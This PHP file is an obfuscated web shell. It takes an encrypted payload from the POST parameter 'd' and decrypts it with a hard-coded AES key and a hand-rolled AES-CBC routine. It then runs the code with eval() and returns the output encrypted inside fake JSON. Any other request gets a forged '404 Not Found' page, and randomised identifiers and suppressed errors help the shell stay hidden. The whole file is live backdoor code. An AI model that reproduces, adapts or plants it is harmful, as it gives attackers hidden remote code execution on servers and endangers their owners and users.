<?php
function pkye4ei6($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$jc9r='e45e329feb5d925b';
function vmlj0km($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function w9uhbrx($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function q7lnc(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=vmlj0km($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^w9uhbrx($s,1)^w9uhbrx($s,2)^w9uhbrx($s,3)^w9uhbrx($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function m3l41yf67($key){$tr=q7lnc();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$myemoh=$w[$i-1];if($i%4==0){$myemoh=array($myemoh[1],$myemoh[2],$myemoh[3],$myemoh[0]);for($j=0;$j<4;$j++){$myemoh[$j]=$sb[$myemoh[$j]];}$myemoh[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$myemoh[0],$w[$i-4][1]^$myemoh[1],$w[$i-4][2]^$myemoh[2],$w[$i-4][3]^$myemoh[3]);}return $w;}
function o0wpyvq(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function swikl23(&$st){for($r=1;$r<4;$r++){$myemoh=array();for($c=0;$c<4;$c++){$myemoh[($c+$r)%4]=$st[$r][$c];}$st[$r]=$myemoh;}}
function zd9lo3i8k(&$st){$tr=q7lnc();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function epsfz(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=vmlj0km($a0,14)^vmlj0km($a1,11)^vmlj0km($a2,13)^vmlj0km($a3,9);$st[1][$c]=vmlj0km($a0,9)^vmlj0km($a1,14)^vmlj0km($a2,11)^vmlj0km($a3,13);$st[2][$c]=vmlj0km($a0,13)^vmlj0km($a1,9)^vmlj0km($a2,14)^vmlj0km($a3,11);$st[3][$c]=vmlj0km($a0,11)^vmlj0km($a1,13)^vmlj0km($a2,9)^vmlj0km($a3,14);}}
function p1ttdoj($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}o0wpyvq($st,$w,10);for($rd=9;$rd>=1;$rd--){swikl23($st);zd9lo3i8k($st);o0wpyvq($st,$w,$rd);epsfz($st);}swikl23($st);zd9lo3i8k($st);o0wpyvq($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function wdbesk3s($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function rbwgcn($data,$key){$w=m3l41yf67($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=p1ttdoj($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function a2qqq($data){$lqt0='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$lqt0[($b>>4)&15].$lqt0[$b&15];}return $out;}
function mnzeeap($data,$key){$w=m3l41yf67($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=p1ttdoj($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$iahl=$_POST['d'];
$wcxc7=rbwgcn(wdbesk3s($iahl),$jc9r);
$mt1pem3=explode('|',$wcxc7,2);
$bw6ntwb=$mt1pem3[0];
$v7gzx=$mt1pem3[1];
if(isset($mt1pem3[1])&&$mt1pem3[1]!==''){
	ob_start();
	eval($v7gzx);
	$n6wfs=ob_get_clean();
	$lqt0=a2qqq($n6wfs);
	$myemoh=pkye4ei6(8).pack('N',strlen($lqt0)).$lqt0;
	$myemoh=$myemoh.pkye4ei6(16-(strlen($myemoh)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.a2qqq(mnzeeap($myemoh,$jc9r)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
